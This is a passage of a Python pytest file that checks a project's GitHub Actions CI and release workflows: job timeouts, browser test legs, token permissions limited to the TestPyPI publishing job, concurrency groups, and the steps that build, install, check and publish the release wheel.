        needs ``dev-build``, so it skips with it."""
        condition = re.search(
            r"^    if: >-\n((?:      .*\n)+)", job(CI_WORKFLOW, "dev-build"), re.M
        )
        assert condition is not None, "dev-build no longer says which runs build one"
        said = " ".join(condition.group(1).split())
        assert "github.repository == 'Sauci/ddd'" in said
        assert "github.event_name == 'push' && github.ref == 'refs/heads/master'" in said
        assert "github.event.pull_request.head.repo.full_name == github.repository" in said
        assert "needs: dev-build" in job(CI_WORKFLOW, "dev-publish")

    def test_only_the_job_that_publishes_can_ask_for_a_token(self) -> None:
        """``npm ci`` runs the install scripts of every package the pages depend on, and a build
        runs whatever its backend is: the publishing action's own documentation asks for the
        build and the upload to be separate jobs, and for the token on the second alone, which
        is how publish.yml has it too. The second checks nothing out and installs nothing, so no
        code of the repository runs beside the token: its python is the runner's own, reading
        the workflow's own lines on its standard input."""
        granted = [line for line in uncommented(CI_WORKFLOW).splitlines() if "id-token:" in line]
        assert len(granted) == 1, f"ci.yml is to grant a token once, and grants {granted}"
        publish = uncommented(job(CI_WORKFLOW, "dev-publish"))
        assert "id-token: write" in publish, (
            "the one job that may ask for a token is not dev-publish"
        )
        for code in ("actions/checkout", "setup-python", "tools/", "npm ", " -m "):
            assert code not in publish, f"dev-publish runs {code.strip()}"
        # The summary prints an install line; running one is another thing.
        assert not re.search(r"^\s*(?:- )?(?:run: )?pip ", publish, re.M), "dev-publish runs pip"
        pythons = [publish[found.start() :] for found in re.finditer(r"\bpython", publish)]
        assert pythons, "no python is recognised in dev-publish, so this weighs nothing"
        assert all(python.startswith(("python3 - ", "python3 -I - ")) for python in pythons), (
            "dev-publish runs a python program other than the lines the workflow hands it"
        )

    def test_it_publishes_to_testpypi_alone_from_the_environment_the_page_registers(self) -> None:
        """An upload without ``repository-url`` goes to pypi.org. And only a re-run may pass
        over a file already there: on a first attempt that file came from another run - planted
        by one, or published by a ``ci.yml`` renamed since, whose numbers have restarted - and
        passing over it in silence would leave the run's summary naming somebody else's build."""
        publish = uncommented(job(CI_WORKFLOW, "dev-publish"))
        assert "repository-url: https://test.pypi.org/legacy/" in publish
        assert "skip-existing: ${{ github.run_attempt != '1' }}" in publish
        environment = re.search(r"environment:\n\s+name: ([\w-]+)", publish)
        assert environment is not None, "dev-publish names no environment for the publisher"
        assert environment.group(1) == "testpypi-dev"
        assert f"``{environment.group(1)}``" in PAGES["docs/developer_documentation.rst"]


class TestTheCiRun:
    """What part 19a asked of ci.yml (spec §4): the journeys on three legs, a timeout on every
    job, and a manual run that repeats the journeys and runs nothing else."""

    def test_every_job_has_a_timeout(self) -> None:
        """GitHub's own default is 360 minutes: a gui job once hung 24 of them installing a
        browser, and would have held the run, and any re-run of its failed jobs, for the rest.
        Each job's own limit, as ci.yml states it; ``None`` would be a job that has none. The
        gui legs take 30 minutes on an ordinary run, and 150 on a hunt (``inputs.repeat`` above
        1); the test legs 40, the windows ones taking 15.9 to 20.9 minutes in CI runs 43664431438
        and 43667157867."""
        limits = {}
        for name in job_names(CI_WORKFLOW):
            limit = re.search(r"^    timeout-minutes: (.+)$", job(CI_WORKFLOW, name), re.M)
            limits[name] = None if limit is None else limit.group(1)
        assert limits == {
            "test": "40",
            "lint": "10",
            "container": "20",
            "extension": "15",
            "gui": "${{ inputs.repeat > 1 && 150 || 30 }}",
            "gui-screenshots": "20",
            "dev-build": "25",
            "dev-publish": "10",
        }

    def test_the_journeys_run_on_three_legs(self) -> None:
        legs = re.findall(r"- os: (\S+)\n\s+browser: (\S+)", uncommented(job(CI_WORKFLOW, "gui")))
        assert sorted(legs) == [
            ("ubuntu-latest", "chromium"),
            ("windows-latest", "chromium"),
            ("windows-latest", "msedge"),
        ]

    def test_edge_is_the_runner_s_own_and_the_install_is_bounded(self) -> None:
        """Ten minutes (ruling P19a-6): a stalled download still fails in minutes, and a healthy
        install on the windows chromium leg took 2 m 54 s in run 37688993981 and 3 m 36 s in run
        37695365124, 3 m 19 s of it --with-deps installing Media Foundation - five would fail a
        slow day's."""
        install = step(job(CI_WORKFLOW, "gui"), "Install Playwright's Chromium")
        assert "if: matrix.browser == 'chromium'" in install
        assert re.findall(r"^ +timeout-minutes: (.+)$", install, re.M) == ["10"]
        journeys = step(job(CI_WORKFLOW, "gui"), "Run the journeys")
        assert "PLAYWRIGHT_CHANNEL: ${{ matrix.browser == 'msedge' && 'msedge' || '' }}" in journeys

    def test_the_manual_run_asks_how_many_times(self) -> None:
        dispatch = CI_WORKFLOW.split("\n  workflow_dispatch:", 1)[1].split("\npermissions:", 1)[0]
        assert "repeat:" in dispatch
        assert "type: number" in dispatch
        assert "default: 1" in dispatch

    def test_a_hunt_repeats_every_journey(self) -> None:
        journeys = step(job(CI_WORKFLOW, "gui"), "Run the journeys")
        assert "npm run e2e -- --repeat-each=${{ inputs.repeat || 1 }}" in journeys

    def test_a_hunt_runs_the_journeys_alone(self) -> None:
        """Every job but the gui legs is skipped by a hunt; the development build already
        publishes nothing on a manual run (``test_only_this_repository_publishes_one``)."""
        alone = {"gui", "dev-build", "dev-publish"}
        unskipped = [
            name
            for name in job_names(CI_WORKFLOW)
            if name not in alone
            and "\n    if: ${{ !(inputs.repeat > 1) }}\n" not in job(CI_WORKFLOW, name)
        ]
        assert unskipped == [], f"these jobs would run during a hunt: {unskipped}"

    @pytest.mark.parametrize("repeat", [1, 5], ids=["an ordinary dispatch", "a hunt"])
    def test_a_dispatch_s_repeat_decides_what_runs(self, repeat: int) -> None:
        """Read over a dispatch as the runner reads it: a repeat of 1, the default, is an ordinary
        run, every job but the development builds, which publish nothing on a dispatch; above
        1 it is a hunt, and only the gui legs run."""
        context = ci_run("workflow_dispatch", "refs/heads/feature", repeat=repeat)
        names = job_names(CI_WORKFLOW)
        ran = [name for name in names if job_runs(CI_WORKFLOW, name, context)]
        ordinary = [name for name in names if name not in ("dev-build", "dev-publish")]
        assert ran == (["gui"] if repeat > 1 else ordinary)

    def test_the_job_s_name_carries_its_browser(self) -> None:
        """Two of the three legs share windows-latest, chromium and msedge: without the
        browser in its name, a run's job list would show two legs both called
        "gui (windows-latest)", and a reader - or a later task reading a run's jobs by name -
        could not tell which is which (spec §4: "gui (windows-latest, msedge)")."""
        assert "name: gui (${{ matrix.os }}, ${{ matrix.browser }})" in job(CI_WORKFLOW, "gui")

    def test_the_failure_report_s_name_carries_the_browser_too(self) -> None:
        """The same two legs, chromium and msedge on windows-latest: with the pre-existing
        playwright-report-${{ matrix.os }} alone, both would upload their report under that
        one name, and overwrite: true lets whichever leg finishes last silently discard the
        other's diagnostic report."""
        gui = job(CI_WORKFLOW, "gui")
        assert "- if: failure()\n" in gui, "the gui job no longer uploads a report on failure"
        upload = gui.split("- if: failure()\n", 1)[1]
        assert "name: playwright-report-${{ matrix.os }}-${{ matrix.browser }}" in upload

    def test_the_windows_chromium_leg_maps_a_drive_for_its_journey(self) -> None:
        mapped = step(job(CI_WORKFLOW, "gui"), "Map a drive for the mapped-drive journey")
        assert "if: runner.os == 'Windows' && matrix.browser == 'chromium'" in mapped
        assert "New-SmbShare" in mapped and "net use M:" in mapped
        assert "DDD_MAPPED_DRIVE=M:" in mapped
        # A PowerShell script, and a share the journey can write to: it edits the copy it serves,
        # and finds every file named under this network path (mapped.spec.ts), mapped for this
        # logon alone. The directory shared is made first, in the runner's own temporary one.
        assert "shell: pwsh" in mapped
        assert "-FullAccess" in mapped
        assert r"net use M: \\localhost\ddd-mapped /persistent:no" in mapped
        assert '$shared = Join-Path $env:RUNNER_TEMP "ddd-mapped"' in mapped
        assert "New-Item -ItemType Directory -Path $shared" in mapped

    def test_the_drive_is_named_to_the_journeys_that_follow(self) -> None:
        """Broken any of these ways, mapped.spec.ts is left out where it was to run, and the leg
        passes without it: the drive named to the mapping step alone rather than to the steps
        after it, or named only once the journeys have run, or under another name than the one
        playwright.config.ts chooses the journey by."""
        gui = job(CI_WORKFLOW, "gui")
        mapped = step(gui, "Map a drive for the mapped-drive journey")
        assert '"DDD_MAPPED_DRIVE=M:" | Out-File -FilePath $env:GITHUB_ENV -Append' in mapped
        assert gui.index("- name: Map a drive for the mapped-drive journey") < gui.index(
            "- name: Run the journeys"
        )
        config = (ROOT / "gui" / "playwright.config.ts").read_text(encoding="utf-8")
        assert 'testIgnore: process.env.DDD_MAPPED_DRIVE ? [] : ["**/mapped.spec.ts"]' in config


def publish_run(
    event_name: str, ref: str, target: str = "", run_id: str = "43", *, called: bool = False
) -> dict[str, Any]:
    """The context a run of Publish gives its jobs, on the ubuntu runner they all run on - or,
    ``called``, the context it gives ``ci.yml``, which it calls. GitHub documents a called
    workflow as given its caller's ``github`` context, with the caller's name in
    ``github.workflow``, and as ``inputs`` only those the call passes, which Publish passes none
    of. A dispatch of Publish has its ``target``; a release, no input at all."""
    return {
        "github": {
            "event_name": event_name,
            "ref": ref,
            "ref_name": ref.split("/", 2)[2],
            "sha": TAGGED,
            "run_id": run_id,
            "workflow": "Publish",
            "repository": "Sauci/ddd",
            "event": {},
        },
        "runner": {"os": "Linux"},
        "inputs": {"target": target} if event_name == "workflow_dispatch" and not called else {},
    }


def ci_run(
    event_name: str, ref: str, run_id: str = "44", os: str = "Linux", repeat: int = 1
) -> dict[str, Any]:
    """The context a run of ``ci.yml`` started by an event of its own gives a job on one runner:
    its own name in ``github.workflow``, as its ``name:`` gives it, a dispatch's ``repeat``, by
    default its default, and a pull request from a branch of this repository. The name is read,
    not written here: ``ci.yml``'s expressions compare it with a literal to tell its own runs
    from Publish's, so a rename the literals do not follow changes what its own runs do - the
    ``gui`` job's wheel, the cancelling of a superseded run - and fails the tests of both."""
    named = re.search(r"^name: (.+)$", CI_WORKFLOW, re.M)
    assert named is not None, "ci.yml gives itself no name"
    context: dict[str, Any] = {
        "github": {
            "event_name": event_name,
            "ref": ref,
            "ref_name": ref.split("/", 2)[2],
            "sha": MASTER_HEAD,
            "run_id": run_id,
            "workflow": named.group(1),
            "repository": "Sauci/ddd",
            "event": {},
        },
        "runner": {"os": os},
        "inputs": {"repeat": repeat} if event_name == "workflow_dispatch" else {},
    }
    if event_name == "pull_request":
        head = {"repo": {"full_name": "Sauci/ddd"}}
        context["github"]["event"] = {"pull_request": {"head": head}}
    return context


PUBLISH_RUNS = {
    "a release": ("release", "refs/tags/v0.12.0", ""),
    "a dry run": ("workflow_dispatch", "refs/heads/master", "testpypi"),
    "a dispatch from a release's tag": ("workflow_dispatch", "refs/tags/v0.12.0", "pypi"),
}
"""The runs Publish makes, each by its event, its ref and the target a dispatch is given."""


class TestWhatPublishRunsBeforeItUploads:
    """20:M4. Publish ran the python suite again before it built a release, on one of ci's six
    cells, and none of the page's own gates. It now calls ``ci.yml`` whole, on the release's
    commit, and builds once every job of it has passed; then it installs what it built, and
    checks the installation before anything is handed on. The conditions are read over the
    context GitHub documents a called workflow as given (``publish_run(..., called=True)``), as
    the runner evaluates them."""

    @staticmethod
    def concurrency(context: dict[str, Any]) -> tuple[Any, Any]:
        """``ci.yml``'s concurrency group, and whether it cancels the run in progress: an
        expression evaluated, or a literal ``true`` or ``false`` read as YAML reads it."""
        top = CI_WORKFLOW.split("\nconcurrency:\n", 1)[1].split("\n\n", 1)[0] + "\n"
        group, cancels = setting(top, "group", 2), setting(top, "cancel-in-progress", 2)
        assert group is not None and cancels is not None, "ci.yml has no concurrency group"
        literal = {"true": True, "false": False}.get(cancels)
        cancelling = evaluated(cancels, context) if literal is None else literal
        return evaluated(group, context), cancelling

    def test_a_release_calls_ci_whole_before_its_build(self) -> None:
        """Called rather than copied, so that the two cannot drift; with no inputs, so that no
        run of Publish is a hunt; and waited for by the build."""
        call = job(PUBLISH_WORKFLOW, "ci")
        assert setting(call, "uses", 4) == "./.github/workflows/ci.yml"
        assert "\n    with:" not in call, "Publish passes ci.yml inputs, which make a hunt"
        assert "workflow_call" in events(CI_WORKFLOW), "ci.yml cannot be called"
        assert setting(job(PUBLISH_WORKFLOW, "build"), "needs", 4) == "ci"

    @pytest.mark.parametrize(
        ("event_name", "ref", "target"), PUBLISH_RUNS.values(), ids=list(PUBLISH_RUNS)
    )
    def test_every_job_of_ci_runs_for_publish_but_the_development_builds(
        self, event_name: str, ref: str, target: str
    ) -> None:
        """Each gate is a job of Publish's run, and its build waits on all of them: a job a
        release skips counts as passed, so none of them may be skipped. The development builds
        are no gates, and none may run for a release: dev-build runs on a push or a pull
        request alone, and dev-publish only after it."""
        called = publish_run(event_name, ref, target, called=True)
        ran = {name: job_runs(CI_WORKFLOW, name, called) for name in job_names(CI_WORKFLOW)}
        assert ran == {name: name not in ("dev-build", "dev-publish") for name in ran}
        assert job_runs(PUBLISH_WORKFLOW, "build", publish_run(event_name, ref, target))

    def test_a_release_s_gates_are_alone_in_a_group_of_their_own(self) -> None:
        """Publish's run has the release's tag for its ref, as a dispatch of Publish or of
        ``ci.yml`` from that tag has: in one group that cancels the run in progress, the later
        would cancel the release's gates halfway, or the release the later's. Named after
        Publish's run, the group is shared with no other run, and cancels nothing."""
        release = publish_run("release", "refs/tags/v0.12.0", run_id="43", called=True)
        others = [
            publish_run("release", "refs/tags/v0.12.0", run_id="47", called=True),
            publish_run("workflow_dispatch", "refs/tags/v0.12.0", "pypi", "45", called=True),
            publish_run("workflow_dispatch", "refs/heads/master", "testpypi", "46", called=True),
            ci_run("workflow_dispatch", "refs/tags/v0.12.0"),
            ci_run("push", "refs/heads/master"),
        ]
        group, cancels = self.concurrency(release)
        assert cancels is False
        assert group not in {self.concurrency(other)[0] for other in others}

    @pytest.mark.parametrize(
        ("context", "group"),
        [
            (ci_run("push", "refs/heads/master"), "ci-refs/heads/master"),
            (ci_run("pull_request", "refs/pull/5/merge"), "ci-refs/pull/5/merge"),
            (ci_run("workflow_dispatch", "refs/heads/feature"), "ci-refs/heads/feature"),
        ],
        ids=["a push to master", "a pull request", "a dispatch"],
    )
    def test_ci_s_own_runs_keep_their_group(self, context: dict[str, Any], group: str) -> None:
        """A newer run of a ref cancels the one in progress, as it always has."""
        assert self.concurrency(context) == (group, True)

    def test_the_call_allows_what_ci_s_jobs_ask_for_and_nothing_more(self) -> None:
        """GitHub documents a called workflow as able to lower the permissions it is given, and
        never to raise them, and ``dev-publish`` asks for ``id-token: write``: the call allows
        what the jobs of ``ci.yml`` ask for, and nothing they do not, while ``ci.yml``'s own
        ``permissions`` hold every job that asks for nothing to reading."""
        asked: set[str] = set()
        for block in re.finditer(r"^( *)permissions:\n((?:\1  \S.*\n)+)", CI_WORKFLOW, re.M):
            asked |= {line.split("#")[0].strip() for line in block.group(2).splitlines()}
        call = job(PUBLISH_WORKFLOW, "ci") + "\n"
        allowed = re.search(r"^    permissions:\n((?:      \S.*\n)+)", call, re.M)
        assert allowed is not None, "the call allows ci.yml only what Publish allows itself"
        assert {line.split("#")[0].strip() for line in allowed.group(1).splitlines()} == asked
        assert asked == {"contents: read", "id-token: write"}

    def test_the_gui_job_builds_its_wheel_in_ci_s_own_runs_alone(self) -> None:
        """In Publish's run the build job builds the wheel it ships, then installs and checks
        it: a wheel of the gui job there would be a second one of the release's commit."""
        wheel = [
            step
            for step in steps_of(job(CI_WORKFLOW, "gui"))
            if re.search(r"dev_version\.py stamp|-m build|static/index\.html|name: ddd-tool-", step)
        ]
        assert len(wheel) == 4, "the gui job's wheel is no longer stamped, built, checked, uploaded"
        for context, built in [
            (ci_run("push", "refs/heads/master"), True),
            (ci_run("pull_request", "refs/pull/5/merge"), True),
            (ci_run("push", "refs/heads/master", os="Windows"), False),
            (publish_run("release", "refs/tags/v0.12.0", called=True), False),
        ]:
            assert [holds(setting(step, "if", 0), context) for step in wheel] == [built] * 4

    def test_the_wheel_is_installed_and_checked_before_it_is_handed_on(self) -> None:
        """Into a fresh environment, from the file the upload jobs are handed, its dependencies
        from the index; then held to the wheel by ``tools/installed_wheel.py``, through the
        ``ddd`` that installation put on its path, before the artifact is uploaded."""
        build = job(PUBLISH_WORKFLOW, "build")
        install = step(build, "Install the wheel into a fresh environment")
        assert 'python -m venv "$RUNNER_TEMP/installed"' in install
        assert '"$RUNNER_TEMP/installed/bin/python" -m pip install dist/*.whl' in install
        check = step(build, "Check the installed wheel answers as the release")
        assert (
            'python -I tools/installed_wheel.py dist/*.whl "$version" '
            '"$RUNNER_TEMP/installed/bin/ddd"'
        ) in check
        order = [
            build.index("run: python -m build"),
            build.index("- name: Check tag matches package version"),
            build.index("- name: Install the wheel into a fresh environment"),
            build.index("- name: Check the installed wheel answers as the release"),
            build.index("uses: actions/upload-artifact"),
        ]
        assert order == sorted(order), "the wheel is handed on before it is installed and checked"

    @pytest.mark.parametrize(
        ("event_name", "ref", "checked"),
        [
            ("release", "refs/tags/v0.12.0", "0.12.0"),
            ("workflow_dispatch", "refs/tags/v0.12.0", "0.12.0"),
            ("workflow_dispatch", "refs/heads/master", "0.0.1"),
        ],
        ids=["a release", "a dispatch from a release's tag", "a dry run from a branch"],
    )
    def test_the_installation_is_held_to_the_tag_s_version(
        self, tmp_path: Path, event_name: str, ref: str, checked: str
    ) -> None:
        """On a release, or a dispatch from a ``v`` tag, ``ddd --version`` has to answer the tag's
        version; a dry run from a branch has no tag, and is held to ``pyproject.toml``'s. Here
        ``pyproject.toml`` states another version than the tag, to tell the two apart: in a run,
        the tag check before this step refuses such a tag. The runner's directory is given as a
        relative one: Git Bash, which runs the step on windows, rewrites an argument starting
        with ``/`` into a windows path before python sees it."""
        (tmp_path / "pyproject.toml").write_text('[project]\nversion = "0.0.1"\n', encoding="utf-8")
        (tmp_path / "tools").mkdir()
        (tmp_path / "tools" / "installed_wheel.py").write_text(
            "import sys\nprint(sys.argv[1:])\n", encoding="utf-8"
        )
        (tmp_path / "dist").mkdir()
        (tmp_path / "dist" / "ddd_tool-0.12.0-py3-none-any.whl").write_bytes(b"")
        build = job(PUBLISH_WORKFLOW, "build")
        ran = run_step(
            step(build, "Check the installed wheel answers as the release"),
            tmp_path,
            GITHUB_EVENT_NAME=event_name,
            GITHUB_REF=ref,
            GITHUB_REF_NAME=ref.split("/", 2)[2],
            RUNNER_TEMP="runner-temp",
        )
        assert ran.returncode == 0, ran.stdout + ran.stderr
        wheel = "dist/ddd_tool-0.12.0-py3-none-any.whl"
        assert ran.stdout == f"{[wheel, checked, 'runner-temp/installed/bin/ddd']}\n"

    POINTING = "Point the description's links into the documentation at this release"
    """The step of Publish's build that has the README, the release's page on the index, link
    the documentation of the release rather than master's (20:M7)."""

    def test_the_description_is_pointed_at_the_release_before_the_build_reads_it(self) -> None:
        """20:M7. A release's page on the index is its README, whose links into the
        documentation followed master: 0.11.0's page sent its reader to pages of what it had not
        got. The build points them at the release before ``python -m build`` reads the README,
        and the installed check, which holds the wheel's description to the release, runs after
        it."""
        build = job(PUBLISH_WORKFLOW, "build")
        order = [
            build.index(f"- name: {self.POINTING}"),
            build.index("run: python -m build"),
            build.index("- name: Check the installed wheel answers as the release"),
        ]
        assert order == sorted(order), "the README is pointed after the build has read it"

    def test_the_step_points_every_link_into_the_documentation_at_the_release(
        self, tmp_path: Path
    ) -> None:
        """Run on this checkout's own README, as the repository writes it, and its
        ``pyproject.toml``: every link into the address ``pyproject.toml`` names as the
        documentation - into ``latest/``, and to the root - names ``v<version>/`` instead, and
        nothing else of the README changes; and ``pyproject.toml``'s ``Documentation`` url,
        which the index shows beside the description, names it too, and nothing else of that
        file changes."""
        source = as_in_the_repository(README)
        manifest = (ROOT / "pyproject.toml").read_bytes().decode("utf-8")
        (tmp_path / "README.md").write_bytes(source.encode("utf-8"))
        (tmp_path / "pyproject.toml").write_bytes(manifest.encode("utf-8"))
        ran = run_step(step(job(PUBLISH_WORKFLOW, "build"), self.POINTING), tmp_path)
        assert ran.returncode == 0, ran.stdout + ran.stderr
        pointed = (tmp_path / "README.md").read_bytes().decode("utf-8")
        release = f"{DOCS_URL}v{__version__}/"
        links = re.findall(LINKED, pointed)
        assert links, "the README links nothing of the documentation, so this weighs nothing"
        assert [link for link in links if not link.startswith(release)] == []
        assert len(links) == source.count(DOCS_URL)
        assert pointed.replace(release, "<the site>") == source.replace(
            f"{DOCS_URL}latest/", "<the site>"
        ).replace(f"<{DOCS_URL}>", "<<the site>>")
        named = (tmp_path / "pyproject.toml").read_bytes().decode("utf-8")
        assert tomllib.loads(named)["project"]["urls"]["Documentation"] == release

        def others(text: str) -> list[str]:
            return [line for line in text.splitlines() if not line.startswith("Documentation = ")]

        assert others(named) == others(manifest)
        assert ran.stdout == (
            f"README.md links {release} {len(links)} times, in place of latest/ and the root, and "
            "pyproject.toml names it as its Documentation url\n"
        )
        # A tree the step pointed is what a release's sdist holds: run over it again, the step
        # finds the site's root under the url it wrote, and leaves both files as they are.
        again = run_step(step(job(PUBLISH_WORKFLOW, "build"), self.POINTING), tmp_path)
        assert again.returncode == 0, again.stdout + again.stderr
        assert (tmp_path / "README.md").read_bytes().decode("utf-8") == pointed
        assert (tmp_path / "pyproject.toml").read_bytes().decode("utf-8") == named
        assert again.stdout.startswith(f"README.md links {release} 0 times,"), again.stdout

    def test_the_readme_and_the_page_say_which_version_the_links_follow(self) -> None:
        """The README is read in two places, the repository and a release's page on the index,
        and says what its links follow in each; the page says what the build does to them, what
        the installed check refuses, and when the directory they lead to is written."""
        readme = flattened(README)
        page = flattened(PAGES["docs/developer_documentation.rst"])
        claims = {
            "README, its rule": "The links below point into the version this README describes",
            "README, in its tree": "in the repository, `latest/`, so that they describe the tree "
            "this README sits in",
            "README, for a release": "in the description PyPI shows for a release, that release's "
            "own directory, which its build points them at",
            "the page, the heading": "A release's page on the index links its own documentation.",
            "the page, why": "The README is the description PyPI shows for a release, and in the "
            "tree its links into the documentation point into ``latest/``, which follows "
            "``master``",
            "the page, what the build does": "So the build points each of them at "
            "``v<version>/``, of the version ``pyproject.toml`` states, the link to the root of "
            "the site among them, and with them ``pyproject.toml``'s ``Documentation`` url, which "
            "the index shows beside the description, in its checkout and before ``python -m "
            "build`` reads the two; nothing of that is committed.",
            "the page, what the check refuses": "The installed check then refuses a wheel whose "
            "``Documentation`` url is not that directory, whose description links the "
            "documentation anywhere else or nothing of it, or that names no ``Documentation`` url "
            "at all.",
            "the page, the gap": "the release's page links pages that are not served yet",
        }
        missing = [
            what
            for what, claim in claims.items()
            if claim not in (readme if what.startswith("README") else page)
        ]
        assert not missing, f"no longer said: {missing}"
        assert "which is what the links below point into" not in readme
        said = comments_of(job(PUBLISH_WORKFLOW, "build"))
        assert (
            "every link into the documentation's address - its root included - and "
            "pyproject.toml's Documentation url, which the index shows beside the description, are "
            "pointed at v<version>/"
        ) in said
        assert "The site's root is the url's, less any version directory it already names." in said
        assert (
            "and where its Documentation url and its description send their reader into the "
            "documentation"
        ) in said

    def test_publish_keeps_what_its_documentation_waits_on(self) -> None:
        """A release's documentation waits on Publish's run (20:I3): on the workflow of that
        name, on a run a published release started, and on its success. So Publish keeps its
        name and its trigger; no job of it, nor of the ci.yml it runs, passes while failing; on
        a release every job of it runs but the dry run's upload, since a job skipped counts as
        passed; and each upload waits on the build, where the tag is checked before anything is
        handed on."""
        named = re.search(r"^name: (.+)$", PUBLISH_WORKFLOW, re.M)
        assert named is not None and named.group(1) == "Publish"
        assert "types: [published]" in events(PUBLISH_WORKFLOW)["release"]
        for workflow in (PUBLISH_WORKFLOW, CI_WORKFLOW):
            assert "continue-on-error" not in uncommented(workflow)
        jobs = PUBLISH_WORKFLOW.split("\njobs:\n", 1)[1]
        names = re.findall(r"^  ([a-z][\w-]*):\n", jobs, re.M)
        release = publish_run("release", "refs/tags/v0.12.0")
        ran = {name: job_runs(PUBLISH_WORKFLOW, name, release) for name in names}
        assert ran == {name: name != "publish-testpypi" for name in names}
        uploads = [
            name
            for name in names
            if re.search(r"gh-action-pypi-publish|gh release upload", job(PUBLISH_WORKFLOW, name))
        ]
        assert uploads == ["extension", "publish-testpypi", "publish-pypi"]
        for name in uploads:
            assert setting(job(PUBLISH_WORKFLOW, name), "needs", 4) == "build", name

    @pytest.mark.parametrize(
        ("event_name", "ref", "target", "uploads"),
        [
            ("release", "refs/tags/v0.12.0", "", ["extension", "publish-pypi"]),
            ("workflow_dispatch", "refs/heads/master", "testpypi", ["publish-testpypi"]),
            ("workflow_dispatch", "refs/tags/v0.12.0", "pypi", ["publish-pypi"]),
            ("workflow_dispatch", "refs/heads/master", "pypi", []),
        ],
        ids=[*PUBLISH_RUNS, "a dispatch to pypi from a branch"],
    )
    def test_each_run_of_publish_uploads_where_its_conditions_say(
        self, event_name: str, ref: str, target: str, uploads: list[str]
    ) -> None:
        """Read over each run Publish makes as the runner reads them: a release attaches the
        .vsix and uploads to pypi.org, the dry run uploads to TestPyPI, a dispatch from a
        release's tag to pypi.org, and one to pypi.org from a branch nowhere."""
        context = publish_run(event_name, ref, target)
        names = ("extension", "publish-testpypi", "publish-pypi")
        assert [name for name in names if job_runs(PUBLISH_WORKFLOW, name, context)] == uploads

    def test_the_changelog_says_what_a_failed_gate_and_the_pinned_sphinx_cost(self) -> None:
        """The entry on a release's gates and pins, and the opening's item naming it, each give a
        failed gate both of its routes - a re-run, or the release made again where the fault is
        in the tagged commit and nothing has reached pypi.org - and each says that the ``docs``
        extra brings the pinned sphinx too, as it does: the metadata hook reads that extra from
        ``requirements-docs.txt``."""
        said = flattened(UNRELEASED)
        routes = (
            "a failing gate fails Publish's run, to be run again as *Re-run failed jobs*, or, "
            "where the fault is in the tagged commit and nothing has reached pypi.org, its "
            "release deleted and created again"
        )
        assert said.count(routes) == 2, "the entry or its item gives a failed gate one route"
        claims = {
            "the item": "an environment installing `requirements-docs.txt`, or the `docs` extra, "
            "has its sphinx replaced by 9.1.1",
            "the entry": "an environment that installs `requirements-docs.txt`, or the `docs` "
            "extra, has its sphinx replaced by 9.1.1",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the changelog no longer names the docs extra in {missing}"
        hooks = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))["tool"]
        extras = hooks["hatch"]["metadata"]["hooks"]["requirements_txt"]["optional-dependencies"]
        assert extras["docs"] == ["requirements-docs.txt"]

    def test_the_page_says_what_publish_runs_before_it_uploads(self) -> None:
        """Where the maintainer reads it: what Publish runs and how, what the run it calls is
        given and does otherwise, and how the wheel is installed and held to itself."""
        said = flattened(PAGES["docs/developer_documentation.rst"])
        claims = {
            "what runs": "``publish.yml`` runs this whole workflow again before it builds a "
            "release, on the release's own commit",
            "how": "It calls ``ci.yml`` as a reusable workflow (``workflow_call``) rather than "
            "keeping a copy of its jobs, so the two cannot drift",
            "what the build waits for": "builds nothing for upload until every job of it has "
            "passed",
            "what it ran before": "It used to run the python suite again on one of the six "
            "cells, and none of the page's own gates",
            "what a called run is given": "A run called so is given Publish's ``github`` context",
            "its inputs": "only the inputs Publish passes, which are none, so the journeys run "
            "once each and nothing is skipped as in a hunt",
            "its group": "the concurrency group is Publish's run's own",
            "its wheel": "the ``gui`` job builds no wheel, Publish building, installing and "
            "checking the one it ships",
            "its development builds": "which run on a push or a pull request alone, never run "
            "for a release",
            "its permission": "The call allows ``id-token: write``, which ``dev-publish`` asks for",
            "when GitHub checks it": "GitHub checks what each asks for as the run starts, "
            "whatever its ``if:``. ``dev-publish`` cannot run in Publish's run",
            "a release's wait": "A release waits on every job of ``ci.yml``, then, its windows "
            "cells and its journeys included, and its documentation waits on the release.",
            "a failed gate's re-run": "*Re-run failed jobs* on Publish's run runs that job again, "
            "on the release's commit, and with it every job that depends on it",
            "what keeps": "The jobs that passed keep their results.",
            "the heading": "Nothing is uploaded until the wheel has been installed and run.",
            "the gates first": "Every job of ``ci.yml`` has passed on the release's commit first",
            "the installation": "The build then installs the wheel it built into a fresh "
            "virtual environment, its dependencies from the index",
            "what it is held to": "holding what it answers to the wheel itself",
            "the version": "``ddd --version`` the version the run publishes - the tag's on a "
            "release",
            "the directories": "``ddd templates-dir`` a directory holding exactly the templates "
            "the wheel carries; ``ddd cmake-dir`` one whose ``Ddd.cmake`` is the wheel's",
            "the page": "``ddd gui``, started, the wheel's ``index.html`` at the address it prints",
            "only then": "Only then is the wheel handed to the jobs that upload it.",
            "what it was": "used to be a listing of the wheel for ``index.html``, and it was "
            "never installed",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the developer page no longer says {missing}"


class TestTheStepsOfARelease:
    """20:M15. The developer page gave an account of the release machinery and no steps: no
    order for merging, waiting, bumping, the notes, the tag and the checks after it, and no word
    on meeting a failed job. An ordered list on the page gives them now, each held here to the
    workflow, the walk or the script it names, and to what it says."""

    LEADS: ClassVar[list[str]] = [
        "Merge",
        "Wait for ci",
        "Bump the version",
        "Write the notes",
        "Rehearse the release",
        "Create the release",
        "Publish runs",
        "Documentation publishes",
        "Check",
        "When a job fails",
        "Leave master's version",
    ]
    """Each step's bold lead, in the order the steps are taken."""

    @staticmethod
    def steps() -> list[str]:
        """The items of the page's ordered list of the steps of a release, each flattened."""
        page = PAGES["docs/developer_documentation.rst"]
        heading = "\nThe steps of a release\n~~~~~~~~~~~~~~~~~~~~~~\n"
        assert heading in page, "the developer page lists no steps of a release"
        section = page.split(heading, 1)[1].split("\nDelivering the editor extension\n", 1)[0]
        return [flattened(item).strip() for item in re.split(r"^#\. ", section, flags=re.M)[1:]]

    def taken(self, lead: str) -> str:
        """The step whose bold lead is ``lead``."""
        found = [step for step in self.steps() if step.startswith(f"**{lead}**")]
        assert len(found) == 1, f"the page has {len(found)} steps led by {lead!r}"
        return found[0]

    def said(self, lead: str, claims: dict[str, str]) -> None:
        """Each of ``claims`` is said by the step led by ``lead``."""
        step = self.taken(lead)
        missing = [what for what, claim in claims.items() if claim not in step]
        assert not missing, f"the step {lead!r} no longer says {missing}"

    def test_they_are_listed_in_the_order_they_are_taken(self) -> None:
